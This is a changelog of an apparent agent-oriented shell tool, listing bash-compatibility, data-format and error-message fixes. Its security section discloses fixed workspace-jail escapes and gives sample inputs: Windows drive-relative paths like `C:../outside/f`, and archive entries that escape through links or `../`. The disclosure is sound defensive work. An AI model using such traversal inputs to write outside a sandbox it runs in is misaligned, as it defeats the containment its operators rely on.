- `yes | head -3` ends: an external program that feeds a plain `head -n N`, `head -N` or `head -c N` is stopped once `head` has what it reads, with status 141 under `pipefail` (SIGPIPE), where the pipeline stage collected its output until the program ended. `seq 1 1000000 | head -1` and `cat bigfile | head -1` were not affected.
- `wc < file` pads its counts to the width of the file's size (`2 3 6`), as GNU does; it padded to 7 as for a pipe. `head` and `tail` print the `==> f <==` header of each readable file when several operands were named and one is missing, word the error as `cannot open 'f' for reading`, and call standard input `standard input` in a header; `tee` takes `/dev/stdout` and `/dev/stderr` as files; `$HOSTTYPE` is set. `unset HOME; cd` fails with `HOME not set` (status 1) on Windows too.
- `> /dev/stdout`, `> /dev/stderr` (also `/dev/fd/1`, `/dev/fd/2` and `&>`), `< /dev/stdin` and `cat /dev/stdin` work as in bash on Linux: they name this command's own streams. `/dev/tty` is the terminal, or `No such device or address` (status 1) when there is none. `cmd < <(cmd)` and `cmd > >(cmd)` are refused as a process substitution (exit 77, with the line), not reported as a redirection without a target (E_PARSE, exit 2).
- `ish -b` runs `command -v NAME...` (the name of a builtin or an in-process utility, else the path of a program on PATH; status 1 when none is found) and `${#1}`. `$UID` and `$EUID` (1000 on Windows), `$OSTYPE` (`msys` on Windows, `linux-gnu`, `darwin`), `$BASH_VERSION` (`5.2.0(1)-ish`) and `$HOSTNAME` are set, where they were empty and `[ "$EUID" -eq 0 ]` printed `integer expression expected`.
- On Windows, `$( )` reads the CRLF line ends of a program that ran inside it as LF, so `[ "$(jq -r .a)" = b ]` holds. The in-process utilities, which write LF, are not touched; bash on Windows does not do this.
- The refusal hints name what to write instead: `set -x` (and `set -euxo pipefail`; `set -euo pipefail` runs), the other `set` options, `command` and `type` (`command -v NAME`), `local`, `declare`, `readonly`, `let`, `getopts`, `eval`, `exec`, `shopt`, `${@:2}`, `${BASH_SOURCE[0]}` (use `$0`) and the arithmetic command `((i++))`, which was reported as a subshell (write `i=$((i+1))`).
- `to_toml` writes a String that is exactly a TOML datetime (offset datetime, local datetime, local date or local time) unquoted, so `from_toml(text) | to_toml` no longer turns `a = 1979-05-27T07:32:00Z` into a quoted string. A quoted TOML string in the same form also comes back unquoted; AGENTS.md says so.
- `reverse` of a String reverses extended grapheme clusters, so a combining accent stays on its letter and a ZWJ emoji sequence stays whole.
- `from_json("[1, 1e400]")` names the number and its column; before it said only "number out of range".
- Documented: YAML is read as 1.2 core (`0755` is 755), the 128-level JSON nesting limit, an empty table has no columns in Array form, and `format_number` rounds half away from zero (`-0.001` gives "0.00").

- `ish -b` `read` without `-r` treats a backslash as quoting the next character, an IFS separator included, and removes it: `echo 'a\ b c' | { read a b; }` sets `a` to `a b` and `b` to `c`, and `IFS=: read x y` of `a\:b` sets `x` to `a:b` and `y` to empty. `read -n` and `-d` without `-r` are still refused before anything runs.
- `ish -b` `${x#"a*"}`, `${x%"*b"}` and `${x##"a*"}` take the quoted part of the pattern literally, also inside double quotes, and a trailing blank in the operand (`"${x##* }"`) is part of the pattern instead of an "empty word" refusal.
- `ish -b` `test` and `[` follow bash's argument-count rules for up to four words and its precedence parse for more (`[ ! a -o b ]` exits 1; `[ -n -a x ]`, `[ -a -a -a ]` and `[ -o -o -o ]` exit 0; both sides of `-a` and `-o` are always read), and take `-v NAME`, `-o OPTION` and `-R`.
- `ish -b` `printf` writes `%f %F %e %E %g %G` from the exact value of the long double bash reads the argument as, rounded half to even as glibc does: `%.2f` of `0.005` is `0.00`, `%5.1f` of `99.55` is ` 99.6`, `%.20f` of `0.1` is `0.10000000000000000000`. `inf`, `-inf` and `nan` print natively, a length modifier such as `%ld` is skipped, `%c` of an empty argument writes a NUL byte, and a float argument that is not plain decimal text is left to a `printf` on PATH. 8694 formats were compared with bash 5.2 on Linux, all equal.
- `ish -b` `printf %d %i` of a value past 64 bits clamps to the signed range, and `%u %x %X %o` read an unsigned value (so `%u` of `18446744073709551615` is that number and of `-1` is the same), each with bash's `printf: warning: ...: Numerical result out of range` and status 0 (a value that is only partly a number is still `invalid number`, status 1); warnings are written before the output, as bash does.
- `ish -b` `wc` prints the `total` line for several operands when some are missing, and names standard input `-` when `-` is an operand; `tr` fails as GNU does when SET2 holds a class other than `[:upper:]` or `[:lower:]` or one that SET1 does not line up with; `basename` takes `-a`, `-s`, `-z`, `--` and long options (and fails on a missing operand), `dirname` takes `-z` and several operands, and `dirname //a` and `dirname ///a` are `/`.
- `ish -b` `exit -1` exits 255, `exit abc`, `exit ''` and `exit 1x` write `numeric argument required` and end the script with status 2, `exit 1 2` ends it with 1; `cd ''` stays where it is (status 0); `pwd -x` is an invalid option (status 2).
- `ish -b` `sed` runs the `M` flag of `s` in-process (`^`, `$`, `` \` `` and `\'` as GNU reads them), `\u\L&` loses the `\u` as GNU's does, and with `-e` given every plain word is a file (`sed '/b/a\' -e text` reads a file named `/b/a\`); an `-e` script that ends in a backslash outside an `a`, `i` or `c` is left to GNU sed.
- `ish -b` sed matches GNU sed 4.9 in more cases. `0,/re/` is a range that starts open, so it ends at the first line that matches, the first line included (it printed nothing before); `0p`, `0,3p` and `0!p` are `invalid usage of line address 0`, status 1. The empty regex `//` (in an address or in `s//X/`) is the last regex used when the program runs, in both; with none the program stops with `no previous regular expression` and status 1, after the output already written. `\0` in a replacement is `&`; `\xHH`, `\oNNN`, `\dNNN` and `\cX` name a character in a pattern and in a replacement, and `\a`, `\f`, `\r` and `\v` are the control characters there too (`\r` was the letter `r`). The text of `a`, `i` and `c` reads the same escapes (`a hello\nworld` is two lines) and drops any other backslash. A script GNU rejects is rejected with status 1 and nothing runs: `s/b/\1/` with no group (`invalid reference \1 on `s' command's RHS`), `2{p}3{p}` (`extra characters after command`), an unmatched `}`. A BRE `*` after `^`, `\(` or `\|` is a literal star, and `` \` `` and `\'` are the start and end of the pattern space; `a**` and an ERE `^*` fall to the GNU error as before. `sed p missing` exits 2, and `sed -i` with no file exits 4. `sed -f /dev/stdin` and `-f -` are refused before anything runs (exit 77); the in-process sed read no script file, and the fallback could not read the pipe.
- The newline a sed pattern space is printed with follows GNU sed: it is left off only for a pattern space that came from a last line that had none. `G` and `g` take that from the hold space and `H` and `h` give it to it, so `printf 'a' | sed 'x;G'` writes `\na` with no newline at the end (it wrote one), and `printf 'a\nb' | sed -n 'H;${x;p}'` ends without one. `q` writes the queued `a` text and then ends a line left without its newline (`printf 'a\nb' | sed 2q` ends in a newline); `Q` writes neither the pattern space nor the queued text.
- `printf` takes bash's options: `-v VAR` (also `-vVAR`) sets VAR to the output, `--` ends the options, and any other option is `invalid option` with status 2, as is a missing format; `printf -v` of a name that is not an identifier is status 2, and of an array element is refused (exit 77). The `%b` argument reads `\NNN` (one to three octal digits, so `\101` is `A` and `\777` is byte 255) as well as `\0NNN`; `%b`, the format and `echo -e` read `\uHHHH` and `\UHHHHHHHH` as the character (`\U0001F600`), and a bare `\u` stays as written.
- `read` takes `-r`, `-s`, `-e`, `-p PROMPT`, `-u 0`, and with `-r` also `-n N` (up to N characters, a newline ends it sooner) and `-d DELIM` (NUL for an empty DELIM). Every other option (`-t`, `-N`, `-a`, `-i`, `-u 3`), `-n` or `-d` without `-r`, and a name that is an array element, is refused before anything runs (exit 77, naming `read -t` and the line); before, `read -n 1 v` printed `unsupported option` and the script went on with `v` empty. `read 1x` and `export 1x=3`, `export x-y=3`, `export =3` and `export ''` are bash's `not a valid identifier`, status 1, and set nothing (they set the variable).
- A redirection to a descriptor that is not open is refused before anything runs (exit 77, `descriptor above 2`): `>&3`, `2>&3`, `3>&1`, `>&9` and `>&10` (bash: `Bad file descriptor`, status 1, nothing written; `>&10` was read as `>&1` and a word `0`), and `>&0`. `export a=(1 2)`, `export a+=(1 2)` and `declare -a a=(...)` are refused with exit 77 naming the array assignment, not a syntax error with exit 2.
- `[ -a FILE ]` and `test -a FILE` are true when FILE exists, and in `[ -e . -a -a . ]` the first `-a` joins two tests.
- `$LINENO` is the line of the command, `$IFS` is space, tab and newline, and `$OPTIND` is 1 when the script has not set them (`set -u` no longer stops on them). `cut -d` of more than one byte (`-d::`, `-d'é'`) is `the delimiter must be a single character`, status 1.
- A failed `${x:?msg}` or an unbound variable under `set -u` ends a command substitution, a group or subshell in a pipeline, and a pipeline stage that is not its last plain command with status 1 (a plain last command and the `-c` string itself stay 127), and the main shell with status 1 when `set -e` is on; the failed expansion in a redirection word fails that command, status 1, and the script goes on.
- `session_redo()` no longer overwrites a file that was edited, or removed, after the undo: it is E_BAD_STATE naming the file (as `undo()` refuses a file changed after its step), the step stays on the redo stack, and `{force: true}` re-applies it anyway. A later step of a multi-step redo that was changed is listed as skipped and ends the redo. The state each undo wrote is kept with the redo step on disk. A redo of several steps in a later process (`ish -c` per call) also takes them in the right order: the redo stack was reloaded oldest id first, so two steps of one file ended on the older content.
- `sql` and `sql_value` over piped rows and JSON/JSONL/CSV/TSV files (not over a SQLite database file) no longer sum text by its leading digits: `sum`, `total` and `avg` on a TEXT value that is not a clean number (`"12x"`, `"1,234.50"`, `"$5"`, `"abc"`, `""`) are E_BAD_ARG naming the value, with a hint to clean and cast it; before, a CSV column of `"1,234.50"`, `"2.000,10"`, `"1 234"`, `"$5"`, `"1,234"` summed to 5.0 and `"12x"` to 12.0. Numbers, NULLs, groups, windows and `DISTINCT` are unchanged, and `count`, `min`, `max` and `group_concat` stay SQLite's. Arithmetic on text (`p * 2`) cannot be intercepted and keeps SQLite's leading-number rule; this is documented in `sql` and AGENTS.md.
- A non-ASCII letter in a name (`.日本`) is E_PARSE with a hint to quote the field, `r["日本"]`, instead of a bare "unknown character".
- `tool_search("read a file")` lists `cat` before `wc` and `bat` (a doc that opens with the query's verb ranks first, then categorised builtins); `tool_search("disk free space")` finds `df`; `tool_search("most changed files git history")` finds `git_log`.
- `ish -b` `sed` runs the commands `= l n N P D h H g G x y Q` in process, with GNU's cycle and hold space, and takes `!` after an address, also inside nested `{ }` blocks. Before, `sed -n '/b/{=;p}'` and `-n '2{h;p}'` printed every line, `sed '2{h;d}'` printed nothing, `sed '2{x;p;x}'` printed the wrong line, and `sed -n '2,4{/c/!p}'` failed with `unknown command: '/'`. A range whose end line was read by `n` or `N` closes without selecting the next line, and `\n` and `\t` in a pattern match a newline and a tab. A script the in-process `sed` still does not run (a label or branch, `w`, `r`) goes to a system sed as written.
- `ish -b` starts a program built on the MSYS or Cygwin runtime (the GNU tools of Git for Windows) with `noglob` added to `MSYS` and `CYGWIN`: the runtime otherwise re-read the command line and mangled a sed script such as `2{p;b};p`, which printed one line.
- `ish -b` creates or truncates every file of a command's redirections, left to right, as bash does: `echo hi > f1 > f2` leaves an empty `f1`, and `: > f1 > f2` truncates an existing `f1`.
- `ish -b` `export z+=2` appends to `z` (and sets an unset `z`), also for several names in one command.
- `ish -b` `printf '%b'` stops all output at a `\c` in its argument, the rest of the format and the later arguments included; `\c` in the format is printed as written, as bash does. `printf` writes octal and `\x` escapes as raw bytes (not U+FFFD), and `%q` quotes as bash does (`a\ b`, `it\'s`, `$'a\nb'`, `''`) where it dropped the quote of `it's`.
- `ish -b` `cut -c` counts bytes, as GNU cut does in a UTF-8 locale, and passes them through unchanged; before, it substituted U+FFFD for a byte cut out of a multi-byte character.
- `ish -b` `cat f nofile f 2>&1` writes the error between the output of the two files, as GNU cat does; it came first.
- `ish -b -c` ends with status 127, as bash 5.2 does, for a failed `${x:?msg}` or an unbound variable under `set -u`; a script file still ends with 1.
- `ish -b` refuses `for ((i=0;i<n;i++))` before anything runs (exit 77, naming the arithmetic `for` loop and its line); it was a parse error (exit 2) with a misleading message.
- `ish -b` `sed` runs `{...}` blocks in process, so `sed -n '2{p;p}'` honours `-n` (it was handed to a system sed that dropped it) and `-e '/a/{' -e p -e '}'` works; `a`, `i` and `c` take their text from the same line or after `a\` and a newline, and an `s` replacement may hold a backslash and a newline; a `;` inside an `s` command no longer splits the script.
- `ish -b` `printf` takes `*` for the width and the precision (`%*d`, `%.*f`, a negative width is `-`) where it printed a literal `n` for the newline, and decodes octal escapes in the format (`\101` is `A`, `\0101` is a backspace and `1`).
- `ish -b` `sort -k2,2n -r` no longer applies the global `-r`, `-n` or `-f` to a key that has an `n` or `r` of its own, as GNU sort does.
- `ish -b` `grep PATTERN DIR` without `-r` exits 2, `cut -f2-1` (and `-c3-2`) fails with "invalid decreasing range" and status 1, and `test`/`[` reads `\( ... \)`, `[ ! = ! ]` and `-t N` (false when the descriptor is not a terminal) and takes `-b -c -p -S -O -G -u -g -k -N` (false on Windows for the ones that need Unix file types or modes), where each failed with status 2.
- `ish -b` applies redirections left to right, so `cmd 2>&1 >/dev/null | wc -l` counts the lines of stderr as bash does, and a redirection word that expands to no name or to several fails with `ambiguous redirect` (status 1) instead of creating a file named after the first word.
- `ish -b` keeps quoted words inside `${x:-"a  b"}` and `${x:+"q  s"}` whole, in double quotes and outside them, where it gave an empty string or collapsed the spaces.
- `ish -b` honours POSIX character classes (`[[:alpha:]]`, `[[:digit:]]`, and the others) in `${x#p}`, `${x##p}`, `${x%p}` and `${x%%p}` patterns and in pathname globs.
- `ish -b` joins `"$*"` with the first character of IFS, and a glob that ends in `/` (`d/*/`) matches only directories.
- `ish -b` `read` without `-r` treats backslash-newline as a line continuation, and each pipeline stage runs as a subshell, so `echo x | read v` leaves `v` unset as in bash.
- `ish -b` refuses the `time` keyword before anything runs (exit 77, naming `time`) instead of running the commands before it and then failing with `time: command not found`; `x+=text` now appends to a plain variable instead of running `x+=text` as a command.
- `ish -b` `cd` accepts `-L`, `-P` and `--`, refuses extra operands (`too many arguments`, status 1) and an unknown option (status 2), and `cd -` after `unset OLDPWD` fails with `OLDPWD not set` even when the process environment holds one.
- The error for a null operand of a comparison or arithmetic operator, and the errors of `sum`, `avg`, `min`, `max`, `sort` and `sort_by` for a null element or key, now say that the value is null (an empty CSV cell or a missing field) and suggest `where(.x != null && ...)` or `coalesce(x, 0)`.
- Agent-mode redaction no longer replaces an empty string under a secret-named field with `[REDACTED]`, so a blank password cell no longer looks set; the stderr count includes only values that were replaced.
- `tool_search` also searches the builtins (their names and signature docs) and lists them first, each row with `kind: "builtin"`; the external OS tool rows follow, now with `kind: "external"`.
- `rm` of a directory fails with E_BAD_ARG before the approval gate, as does `file_move` onto a directory, into a folder that does not exist, or into itself, so no approval token is handed out for a call that cannot succeed.
- The hint on a write into a missing folder no longer says `mkdirp` differs from `mkdir`; both create missing parents.
- `grep` takes `{ignore_case: true}` (grep -i); its help says an inline flag such as `(?i)` is literal in the default basic syntax and needs `{extended: true}`.
- `tree(path, depth)` shows `depth` levels below the path (0 shows the path alone; the default 3 shows three levels); it showed one more.
- `--explain -b` lists each `rm` operand once instead of also listing the bare `rm`.
- `sum` and `math.sum` raise on Int overflow instead of wrapping silently (`sum([9223372036854775807, 1])` was a large negative number).
- `sort` and `sort_by` order an Int against a Float exactly, as `>` does; above 2^53 they could disagree.
- `to_csv` quotes a field holding a bare CR, so it round-trips; `from_csv` names the line of an unterminated quoted field instead of reporting a short row.
- `~` and `$HOME` in `ish -b` use the platform home directory when HOME is unset (Windows), where `~/x` became `/x`.
- Messages: an unknown module member no longer suggests `None` (and is not retryable without a suggestion); an unterminated single-quoted string says single quotes take no escapes; empty-array `min`/`max`/`avg`/`median`/`percentile` say the array is empty; a type error on an uncalled builtin says to call it (`ls()`); method-style calls on literals and arrays, and `.length`, get the "has no methods" hint; `let [a, b]` says destructuring is not supported; `reduce` without an initial value says it is required; `1_000` says digit separators are not supported; `join` names the index and type of an element it cannot join; `rm(path, {recursive: true})` points at `rmdir(path, true)`.
- `--explain` of a missing file is E_NOT_FOUND (exit 66), and a module member that does not exist is noted as an unknown builtin.
- `tar_create` and `tar_extract` run in-process for plain and gzip tars, so a non-ASCII member name no longer crashes the system tar or half-extracts on Windows.
- `glob` patterns ending in `/` return only directories; `path_dirname` and `path_normalize` keep a UNC path's leading `//`.
- `lines` also splits on a lone CR.
- `arr.range` and `map` refuse with E_BUDGET_EXCEEDED before an allocation that would pass the memory limit, instead of aborting the process.
- `from_csv` refuses a quote left open at the end of the text and text after a closing quote, naming the line.
- `x.y` and `x.y(...)` with an undefined `x` are E_UNKNOWN_NAME, as a bare `x` is; `explain` resolves `file.read` and `file_read` as `help` does.
- `help("ai")` and other module names with a same-named builtin carry the builtin's parameters and signature at the top level.
- `ish -b`: `$'...'` decodes `\u`, `\U` and `\c` escapes; `cd -` without a previous directory says `OLDPWD not set`; `~/` uses `/` throughout on Windows; `~` expands after `:` and `=` in assignments.
- Messages: reading a UTF-16 file says it is UTF-16, and a binary file's error points at `crypto_hash_file`; `crypto_hmac` with the algorithm first states its argument order; `zip_create`, `zip_add` and `tar_create` given an Array say to pass names as separate arguments; `proc.info(0)` explains why 0 is refused; a missing handle names the session directory.
- Messages: a field read on a non-Record says what the value is; a wrong-arity callback says the lambda takes the element; `grep` with `recursive` names `search.grep`; `-c` followed by extra arguments says the shell probably split the code at a quote; extraction write failures say "cannot write"; a refused extraction destination is named as given.
- AGENTS.md: every sql row's columns come back in sorted key order; `/`, `!`, `if` and `&&`/`||` rules; the `@type` directive; `error`'s message parameter.
- zip_create and zip_add no longer store the archive being written inside itself.
- An archive written into a folder that does not exist names the folder; a tar read error is no longer described as a signal, and tar_extract of a zip points to zip_extract.
- `undo` of a removed link reports the journal's reason (a link it cannot restore), not the jail's.
- AECON quotes a string cell that reads as a radix number (`"0x1"`).
- `ish -b`: find names the operand it does not support (`-o`, `-exec`); an unmatched glob operand is reported in GNU words; command not found for cp, mv, xargs and unzip says they are outside the in-process subset.
- Hints for `reduce(max, 0)`, `map(str)` and `map(split)` say what to write instead; the annotation type lists name Lambda.
- `ish -b`: rm, rmdir, mkdir, touch, tee and sed -i refusals are GNU text (`rmdir: failed to remove 'src': Directory not empty`, `rm: cannot remove '../x': outside the workspace`), not JSON; an unsupported rm flag is named exactly (`--no-preserve-root`, `-I`); command not found for cp, mv and find names the ish builtin to use.
- Hints for sum, avg, to_csv, from_yaml and sql say what is wrong; a `let` over an annotated name says let, not assign; round/floor/ceil/int errors print a large Float as 1e300; the word-call hint writes `**` whole; ls given options hints at glob.
- `0xff` says radix literals are unsupported and names `int("ff", 16)`; `int("0x1F")` hints at the base form; `from_epoch` of milliseconds says so; an index into an empty Array says it is empty; the indexed-assignment hint covers Records with a computed key.
- Unknown-name hints cover from_timestamp, strip, upcase, downcase, hex, sprintf and bytes; ord and chr say there is no such builtin.
- Docs: journal()'s rows are journal().entries; `--timeout 0` means no deadline; `--explain`'s "approve" means the call needs approval; index_of no longer calls regex_find's offsets byte offsets; format_number and round state that an exact tie rounds away from zero.
- glob no longer re-runs the jail's link walk on every listed entry, so `glob("tree/**/*")` runs near fs_walk's speed.
- db_sqlite_to_csv keeps a newline inside a cell; `c: #comment` in YAML is null; a bad JSONL line names its start; file.replace explains a miss caused only by line endings; db_json_to_sqlite says it takes a path.
- A leading UTF-8 BOM in a script is ignored; `set -u` names `$1`; `if c; body; fi` hints at the missing `then`; a PowerShell statement missing an operand is a parse error; reading deeper than 50 directories under the jail is E_BUDGET_EXCEEDED, not E_UNKNOWN; a missing script is reported by ish, not `run`.
- A glob that matches nothing in cat/grep says "no file matches" and why (a dot-directory `**` skipped, or links leading outside the workspace); help("glob") says `**` skips dot-directories.
- Hints: `&&`/`||` on a Record with a Bool field such as `exists` names the field; is_file/is_dir suggest file.exists and fs_stat; sha256_file and file.hash suggest crypto_hash_file; a Record handle's hint names its Array field; `ish -b` suggests `for x in "$@"` and if/elif for case; sql stopped by --timeout says so; a missing script's hint names the start directory, not the workspace.
- The redaction note counts a `key=value` secret whose value is also a bare key once; date_format names an ISO week written without a weekday.
- help("db") describes sqlite_exec and sqlite_query, and the sqlite_exec approval hint names db.csv_to_sqlite and db.json_to_sqlite; help and unknown-name errors find a bare module member (`csv_to_sqlite`); ontology_search suggests ontology_manifest and ontology_describe.
- Refusal hints for `find -newer`/`-o`, brace expansion, `trap`, functions and `source` say what to write instead.
- `ish -b`: an arithmetic error fails its command and discards the rest of its line, as bash does, instead of ending the script; nesting past 1024 levels is an arithmetic error, not a stack overflow; `grep -A0`/`-B0`/`-C0` and `grep -o` with context print the `--` group separator as GNU grep does.
- `cargo audit` and `cargo deny check` pass again: RUSTSEC-2026-0545 and RUSTSEC-2026-0548 (zip 0.6.6 and 1.1.4, reached only through utoipa-swagger-ui's build script and candle-core's .npz reader, neither built with AES nor reading a stream) and RUSTSEC-2026-0543 (chrono unmaintained, no successor release) are recorded as accepted, with the reasons, in `.cargo/audit.toml` and `deny.toml`.
- `ish -b`: under `grep -o`, a context line prints its matches, as GNU grep does, so `grep -o -v -A1 c` prints the `c` after each selected line, and a line selected by `-o -v` prints nothing; before, `-o -v` printed whole selected lines.
- `fs_tempdir` and `fs_tempfile` work in agent mode: they create under `<workspace>/.ironshell/tmp/`, and the guards that protect the audit log and the RBAC config refused every write there. `.ironshell/tmp/` is now exempt from those two guards; the rest of `.ironshell/` (the audit log, `rbac.toml`, and `tmp` itself) stays protected, and a link under `tmp/` that leads back into `.ironshell/` is still refused.
- Help examples no longer read IronShell's own repo files (`Cargo.toml`, `src/`); each example that reads a file makes its input in a temp directory first, so it runs anywhere.

## [14.0.5] - 2026-11-16

### Security

- Windows: a drive-relative path (`C:..\x`, `C:../outside/f`) could write outside the workspace jail in agent mode or with a workspace set (file.write, append, replace, copy, `ish -b` redirection, tee, touch, mkdir) and read outside it under `ish -b` (cat, ls). Such a path now resolves against the drive's current directory, as Windows does, and the jail, `--explain` and the undo journal all judge that one absolute path.
- `zip_extract`, `unzip` and `tar_extract` (tar, tar.gz, bz2, xz, zst) refuse an entry that would land outside the destination, or outside the workspace when the jail is enforced, through a link or junction that already exists inside it (E_OUTSIDE_WORKSPACE under the jail, E_POLICY_DENY otherwise); such an entry could overwrite a file outside the workspace. Nothing is written before the refusal, and `--explain` predicts it.
- `ish agent serve` runs from its workspace root, so a relative path is read, listed, explained and written against the same folder; started outside its workspace, the server wrote `b.txt` into the workspace but refused to read it back.

### Changed

- Two expressions on one line with no `;` between them are E_PARSE ("separate statements with a newline or `;`"); the first value was silently dropped (`x = 5 6` set x to 5; `let r = ai "hi"` set r to the `ai` function).
- `x | f(a)[i]`, `x | f[i]` and `x | f(a).field` index the pipeline's result; the pipeline value was dropped and `[i]` became its own statement.
- `'it''s'` and triple-quoted strings are E_PARSE with hints; they were silently truncated or empty.
- A Float literal that overflows (`1e400`) is E_PARSE; `from_yaml` refuses `1e400`; `to_yaml` and `to_toml` refuse a non-finite Float, as `to_json` does.
- On Windows, with the jail enforced, a read refuses a name ending in a dot or space as a write does; a name with `<`, `>`, `|`, `"` or a control character, and a reserved device name, is E_BAD_ARG naming the character, not E_OUTSIDE_WORKSPACE or E_NOT_FOUND.
- `unique` (and `arr.unique`) treats `1` and `1.0` as duplicates, as `==` does.
- `archive_test` answers false for a zip or tar holding an entry that extraction would refuse (`../x`, an absolute or drive path).
- A missing file reads "no file at X" from every builtin, and an empty path is named as empty.
- The published crate leaves out `tests/`, `examples/` and `benches/` (161 files, 2.2 MiB compressed, down from 857 files and 3.5 MiB). The 14.0.4 crate was published this way from the v14.0.4 tag plus this change.
- Under `--workspace`, relative paths resolve against the working directory for writes as for reads, so `cd("sub"); file.write("x", ...)` writes `sub/x` and `cd("sub"); file.read("../a")` reads inside the workspace; both were wrong after a `cd`.
- `fs_walk`, `fs_tree` and `fs_du` list a link as an entry and do not follow it.
- On Windows, extraction and `archive_test` refuse the same entries (`a.txt:ads`, `nul.txt`, a name ending in a dot or space), and `ish -b` readers refuse a name Windows would rename and a separator after a file name, as `file.read` does. A refused write name says "write".
- An archive member outside the workspace is E_OUTSIDE_WORKSPACE with the redacted path (it was E_POLICY_DENY with the full path); `sed -i.bak` records the edit and its backup as one journal step.
- A word-call's argument is a whole expression: `print x + 1` prints the sum and `print -1` prints -1 (the operator applied to print's result).
- `--explain` judges only a builtin's path arguments as paths, so `from_json("{...}")` and `sql(...)` are no longer denied; it also predicts the Windows name refusals.
- `crypto_hash` takes the algorithm first, as documented, and refuses two algorithm names as ambiguous; `sort_by` declares its key required.
- `contains` works on an Array (membership, with `==`) and a Record (key present), as the `in` hint suggests.
- Errors name the builtin as written (`hash:`, `from_json:`), not an internal alias or a hyphenated spelling.
- `schema.modules` lists only callable members: 63 entries that named no builtin (among them `crypto.jwt_encode`, `crypto.key_derive`) were withdrawn.
- A word call's argument is a single atom again, and an operator right after its arguments (`len [1,2,3] == 3`, `print x + 1`, `print (1+2) * 3`) is E_PARSE with a hint showing both readings; round 44's whole-expression rule had silently changed `len [1,2,3] == 3`. `(len [1,2,3])`, `print len([1,2])`, `print -x` and `print !true` work.
- `help("module")` always returns the module's members, for all 108 modules (str, platform, ai, jq, shell, crypto and math included); a same-named builtin is kept under `builtin`.
- `net_interfaces` (and its alias `ifconfig`) is read_local, like `hw.network`, so agent mode no longer asks for approval to list local interfaces.
- `rm("*.txt")` is a clear E_BAD_ARG (rm does not expand globs) instead of a false E_OUTSIDE_WORKSPACE.
- `cd` is no longer an undo journal step; undoing a `file.mkdir` of the working directory moves the process out first.
- An uncaught error under `--deterministic` is JSON on stderr, as in agent mode.
- `--explain` treats a name as a known value only when it is bound once, without `mut`, and never assigned again, so a rebound name or a closure over one is no longer judged by its first value; a path computed at run time (concatenation with an unknown part, a collection, a record field, `file.read`, `args()`, `env`) is listed under `unresolved` and makes the verdict `unknown` instead of `allow`. `+` of known strings is folded.
- A builtin name followed by an argument inside a lambda body, record value, call argument or array element is E_PARSE ("word calls work only as statements; write abs(-3)"), so `abs -3` there no longer parses silently as `abs - 3`; `print x, x + 1` gets a hint, and a bad word call in a block reports one error.
- Agent API errors share one JSON shape (`code`, `message`, `hint`) for every status, including 400, 401, 404, 405, 413 and 415 from the HTTP layer; SSE error events carry an error object; pipeline errors carry real codes; `/call` with no body means `{}`.

### Added

- `from_jsonl(text)` and `to_jsonl(array)`, matching what `open()` does for `.jsonl`.
- `from_yaml` reads a block sequence at its key's indent (PyYAML's default output) and plain scalars in flow collections (`a: {b: 1, c: [x, y]}`).
- Trailing commas in Array and Record literals (`[1, 2,]`, `{a: 1,}`).
- Parse hints for a comparison right after a pipeline stage (parenthesize the pipe), `/* */` comments, `finally`, or-patterns, range and rest patterns in `match`, and `.5`.
- `help("file")` (any module name) lists the module's members with a one-line description each.
- Trailing commas in call arguments and lambda parameters; indexing and `.field` after a `|.field` projection (`xs |.n[0]`).
- `call()` accepts module-qualified names (`call("file.read", "a.txt")`); `arr.contains` is the Array form of `contains`.
- `df` and `sys.disk_info` rows carry numeric `size_bytes`, `used_bytes`, `available_bytes` and `use_pct` beside the strings; `sys.mem_info` and `hw.memory` carry `used`; `proc.list` rows carry `memory_bytes`.
- `/call`, `/execute` and pipeline steps accept the tool names each `/schema` format advertises (`ironshell_sqrt`) and module-qualified names; the WebSocket answers an AgentRequest and replies to anything else with the accepted shapes; `/builtins?category=` accepts module names and refuses unknown ones; the Authorization scheme is case-insensitive.

### Fixed

- `from_yaml` refuses `a: x: y` and tab indentation, and ignores a leading BOM; `from_toml` names a table defined twice.
- A duplicate key in a Record literal (`{a: 1, a: 2}`) is E_PARSE; the last value silently won.
- The undo journal records each step's resolved absolute path, and a step whose recorded path cannot be found says so instead of "absent now".
- `tar_create` gives a hint (use zip_create) when the system tar crashes on a non-ASCII name; refusal messages redact `cd("..")` as `[...]/..` like every other path.
- A script that starts with a UTF-8 byte order mark parses (PowerShell 5 writes one by default).
- A piped number is `pow`'s base (`2 | pow(3)` is 8); the `uniq` help no longer claims `-c`; the `round` help states digits 0 to 17; truncated provider tool descriptions end at a whole sentence.
- Better parse hints: a word-call as an assignment's value, a spaced `x [0]`, `fn name(...)` and a braced lambda body.
- Docs: the AGENTS.md quick reference runs as written; llms-full.txt matches `sys.uptime`, `sys.mem_info`, `sys.cpu_info` and `file.patch`.
- `--explain` predicts what agent mode does in more cases: it judges the paths of `file.exists`, `glob` and `file.diff`; follows literal paths through names, interpolation, `map`/`each`/`where` lambdas and calls to named lambdas; resolves `call("mod.member")`; and judges the read operands of `grep`, `head`, `tail`, `sort`, `uniq`, `cut` and `find` under `-b`, as it judged `cat`'s.
- System information: Windows swap is the pagefile's size and use (it was commit minus RAM); a process with no known start time gives null, not 1970; `proc.list` and `proc.info` agree on `name` and `memory_bytes`, and `proc.info`'s `start_time` is ISO 8601; `sys.users` `last_logon` is ISO 8601; `cpu_info().mhz` is an Int; `sys.boot_time` agrees across calls; the `sys.load_avg` hint points at a builtin that reports load; an unknown pid reads "no process with pid N"; help lists the real fields.
- Messages: `crypto_hash` and `pow` name the builtin as called, `crypto_hash` names a non-String data argument and refuses a piped value plus a second argument, `contains` names its three subject types, and `len`, `sum`, `avg`, `keys` and others name a type (`got Bool`) instead of Rust's debug form; the `unzip` help example shows E_NOT_FOUND.
- `tar_create`'s hint for non-ASCII names (the system tar crashes on them on Windows) also covers names inside folder members.
- The nesting-limit error states the real limit; `examples/plugins/math_utils.ish` and `samples/IronShell/pattern_matching.ish` parse, and the shipped-scripts test covers every subfolder.
- Docs: `db.sqlite_query` takes the database path (`sqlite_open` returns true); SQL returns Bool as 1/0 and `select *` in sorted key order; the OpenAPI spec matches the server (health status, stateless eval, operator approval, timeout status).

## [14.0.4] - 2026-11-14

### Changed

- MCP (`ish mcp stdio`): every tool result's text is JSON (a String stays plain text) and carries `structuredContent`; a Record no longer prints in IronShell's display form.
- MCP: a batch request gets one -32600 reply with id null (batches are not part of protocol 2025-06-18); an id of null, a missing or wrong `jsonrpc`, or a non-object message is -32600; params that are not an object or array are -32602. Every malformed line gets a reply.
- An Int literal too large for 64 bits is E_PARSE, naming the literal; it read as 0. `-9223372036854775808` is accepted, and a size suffix that overflows (`9223372036854775807G`) is refused.
